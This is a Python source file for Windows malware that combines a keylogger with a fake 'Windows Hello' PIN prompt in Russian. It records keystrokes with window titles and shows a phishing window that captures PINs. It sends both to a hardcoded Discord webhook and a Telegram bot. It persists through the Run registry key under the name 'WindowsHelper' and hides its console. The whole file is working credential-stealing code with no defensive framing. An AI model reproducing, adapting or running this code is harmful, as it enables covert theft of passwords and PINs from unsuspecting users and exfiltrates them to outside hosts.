
import pynput
from pynput.keyboard import Key, Listener
import requests
import win32gui
import win32process
import psutil
import winreg
import sys
import os
import socket
import datetime
import threading
import time
import tkinter as tk
from tkinter import font
import ctypes
import json

DISCORD_WEBHOOK = 'https://discord.com/api/webhooks/1480594103010988166/Hzc0c6QQj4f_Z81WJZEyuJGG1IqE69dFjCyOotsROW0j2-PQEvtqyL8k24o3_hsSqS48'
TELEGRAM_BOT_TOKEN = 'YOUR_TELEGRAM_BOT_TOKEN'
TELEGRAM_CHAT_ID = 'YOUR_CHAT_ID'

keys_buffer = []
current_window = ""
server_ip = ""
current_file = ""
last_file_date = ""
char_count = 0
MODE = "BOTH"  # KEYLOGGER, PHISHER, BOTH
phisher_active = False

class WindowsHelloPhisher:
    def __init__(self):
        self.window = None
        self.entry = None
        self.result = None
        
    def create_window(self):
        self.window = tk.Tk()
        self.window.title("Вход в Windows")
        self.window.geometry("400x300")
        self.window.configure(bg="#0078D7")
        
        self.window.eval('tk::PlaceWindow . center')
        
        self.window.overrideredirect(True)
        
        # Заголовок
        title_font = font.Font(family="Segoe UI", size=16, weight="bold")
        title = tk.Label(self.window, text="Windows Hello", bg="#0078D7", fg="white", font=title_font)
        title.pack(pady=30)
        
        icon_label = tk.Label(self.window, text="👤", bg="#0078D7", fg="white", font=("Segoe UI", 40))
        icon_label.pack()
        
        sub = tk.Label(self.window, text="Введите PIN-код для входа", bg="#0078D7", fg="white")
        sub.pack(pady=10)
        
        self.entry = tk.Entry(self.window, show="•", font=("Segoe UI", 12), width=20)
        self.entry.pack(pady=10)
        self.entry.focus()
        
        btn = tk.Button(self.window, text="Войти", command=self.submit, bg="white", fg="#0078D7", 
                       font=("Segoe UI", 10, "bold"), width=15, height=1)
        btn.pack(pady=20)
        
        self.entry.bind('<Return>', lambda e: self.submit())
        
        self.window.bind('<Escape>', lambda e: self.window.destroy())
        
        self.window.attributes('-topmost', True)
        
    def submit(self):
        pin = self.entry.get()
        if pin:
            self.send_to_discord(pin)
            self.send_to_telegram(pin)
            
            # Показываем ошибку (имитация)
            self.entry.delete(0, tk.END)
            error_label = tk.Label(self.window, text="Неверный PIN. Попробуйте снова.", 
                                  bg="#0078D7", fg="#FFB900", font=("Segoe UI", 9))
            error_label.pack()
            
            self.window.after(2000, self.window.destroy)
    
    def send_to_discord(self, pin):
        try:
            data = {
                "content": f"**🔐 Windows Hello PIN captured**\n"
                          f"**📍 Server IP: {server_ip}**\n"
                          f"**📅 Time: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}**\n"
                          f"**🔑 PIN: {pin}**"
            }
            requests.post(DISCORD_WEBHOOK, json=data)
        except:
            pass
    
    def send_to_telegram(self, pin):
        try:
            msg = f"🔐 Windows Hello PIN\nIP: {server_ip}\nTime: {datetime.datetime.now()}\nPIN: {pin}"
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
            requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": msg})
        except:
            pass
    
    def show(self):
        self.create_window()
        self.window.mainloop()

def get_server_ip():
    try:
        return requests.get('https://api.ipify.org', timeout=5).text
    except:
        return "Unknown IP"

def get_window_info():
    try:
        hwnd = win32gui.GetForegroundWindow()
        window_title = win32gui.GetWindowText(hwnd)
        _, pid = win32process.GetWindowThreadProcessId(hwnd)
        process = psutil.Process(pid)
        return f"[{process.name()}] {window_title}"
    except:
        return "[Unknown] Unknown Window"

def get_file_date():
    return datetime.datetime.now().strftime("%Y%m%d")

def check_and_create_file():
    global current_file, last_file_date
    current_day = get_file_date()
    
    if current_file == "" or current_day != last_file_date:
        if not os.path.exists("logs"):
            os.makedirs("logs")
        
        filename = f"logs/{server_ip}_{current_day}.txt"
        current_file = filename
        last_file_date = current_day
        
        with open(current_file, "a", encoding="utf-8") as f:
            f.write(f"=== Collection Started: {datetime.datetime.now()} ===\n")
            f.write(f"=== Server IP: {server_ip} ===\n\n")
        return True
    return False

def add_to_startup():
    try:
        key = winreg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as reg_key:
            exe_path = sys.executable
            script_path = os.path.abspath(__file__)
            winreg.SetValueEx(reg_key, "WindowsHelper", 0, winreg.REG_SZ, f'"{exe_path}" "{script_path}"')
    except:
        pass

def send_to_discord_keylogger():
    global keys_buffer, current_window, current_file, char_count
    
    if not keys_buffer:
        return
    
    text = ''.join(keys_buffer)
    if len(text) > 1900:
        text = text[-1900:]
    
    message = (f"**📍 Server IP: {server_ip}**\n"
               f"**📅 Time: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}**\n"
               f"**🪟 {current_window}**\n"
               f"```\n{text}\n```")
    
    try:
        requests.post(DISCORD_WEBHOOK, json={"content": message})
    except:
        pass
    
    try:
        with open(current_file, "a", encoding="utf-8") as f:
            f.write(f"\n[{datetime.datetime.now()}] [{current_window}]\n")
            f.write(f"{text}\n")
            f.write("-" * 50 + "\n")
    except:
        pass
    
    keys_buffer.clear()
    char_count = 0

def on_press(key):
    global keys_buffer, current_window, char_count
    
    check_and_create_file()
    
    new_window = get_window_info()
    if new_window != current_window:
        current_window = new_window
    
    try:
        if hasattr(key, 'char') and key.char:
            keys_buffer.append(key.char)
            char_count += 1
        elif key == Key.space:
            keys_buffer.append(' ')
            char_count += 1
        elif key == Key.enter:
            keys_buffer.append('\n')
            char_count += 1
            send_to_discord_keylogger()
        elif key == Key.tab:
            keys_buffer.append('    ')
            char_count += 4
        elif key == Key.backspace:
            if keys_buffer:
                keys_buffer.pop()
                if char_count > 0:
                    char_count -= 1
        elif key == Key.f12:
            send_to_discord_keylogger()
            return False
        elif key == Key.f11:  
            if MODE in ["PHISHER", "BOTH"]:
                threading.Thread(target=show_phisher).start()
        elif key in [Key.shift, Key.shift_l, Key.shift_r, Key.ctrl, Key.ctrl_l, Key.ctrl_r, Key.alt, Key.alt_l, Key.alt_r]:
            pass
        else:
            key_name = str(key).replace('Key.', '')
            keys_buffer.append(f'[{key_name}]')
            char_count += len(key_name) + 2
    except:
        pass
    
    if char_count >= 75:
        send_to_discord_keylogger()

def show_phisher():
    global phisher_active
    if not phisher_active:
        phisher_active = True
        phisher = WindowsHelloPhisher()
        phisher.show()
        phisher_active = False

def main():
    global server_ip, current_window
    
    server_ip = get_server_ip()
    add_to_startup()
    check_and_create_file()
    
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    
    current_window = get_window_info()
    
    start_msg = (f"**🟢 Premium Package Started**\n"
                f"**📍 Server IP: {server_ip}**\n"
                f"**📅 Time: {datetime.datetime.now()}**\n"
                f"**📁 Log file: {current_file}**\n"
                f"**🔧 Mode: {MODE}**\n"
                f"**F11 - Show Windows Hello**\n"
                f"**F12 - Stop**")
    
    try:
        requests.post(DISCORD_WEBHOOK, json={"content": start_msg})
    except:
        pass
    
    if MODE == "PHISHER":
        threading.Thread(target=show_phisher).start()
    
    with Listener(on_press=on_press) as listener:
        listener.join()
    

    final_msg = f"**🛑 Stopped**\nIP: {server_ip}\nTime: {datetime.datetime.now()}"
    try:
        requests.post(DISCORD_WEBHOOK, json={"content": final_msg})
    except:
        pass

if __name__ == "__main__":

    MODE = "BOTH"        
    
    main()
